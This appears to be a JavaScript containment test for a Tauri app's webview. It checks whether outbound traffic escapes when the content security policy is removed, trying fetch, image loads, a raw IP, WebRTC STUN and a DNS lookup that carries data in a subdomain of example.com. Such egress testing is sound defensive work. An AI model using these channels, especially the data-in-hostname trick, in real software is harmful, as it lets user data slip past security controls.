// Runs without a content policy, as if an attacker had removed it.
const { invoke } = window.__TAURI__.core;
const name = location.search.slice(1);
const within = (promise) =>
  Promise.race([promise, new Promise((_, no) => setTimeout(() => no("no answer"), 8000))]);

const tries = {
  fetch: async () => (await fetch("https://example.com/", { mode: "no-cors" }), "reached"),
  image: () => new Promise((yes, no) => {
    const i = new Image();
    i.onload = () => yes("reached");
    i.onerror = () => no("refused");
    i.src = "https://www.wikipedia.org/static/favicon/wikipedia.ico";
  }),
  "address without a name": async () => (await fetch("https://1.1.1.1/", { mode: "no-cors" }), "reached"),
  WebRTC: () => new Promise((yes) => {
    const c = new RTCPeerConnection({ iceServers: [{ urls: "stun:stun.l.google.com:19302" }] });
    c.createDataChannel("x");
    c.onicecandidate = (e) => {
      if (e.candidate?.type === "srflx") yes("reached");
      if (!e.candidate) yes("refused");
    };
    c.createOffer().then((o) => c.setLocalDescription(o));
  }),
  // The name itself could carry data. The check looks for it in Windows' name cache.
  "look up a name": async () => {
    const link = document.createElement("link");
    link.rel = "dns-prefetch";
    link.href = `https://salus-${name}.example.com`;
    document.head.append(link);
    await fetch(`https://salus-${name}.example.com/`, { mode: "no-cors" });
    return "reached";
  },
};

(async () => {
  for (const [what, run] of Object.entries(tries)) {
    const result = await within(run()).catch((e) => String(e?.message ?? e));
    await invoke("report", { what, result });
  }
  await invoke("finish");
})();
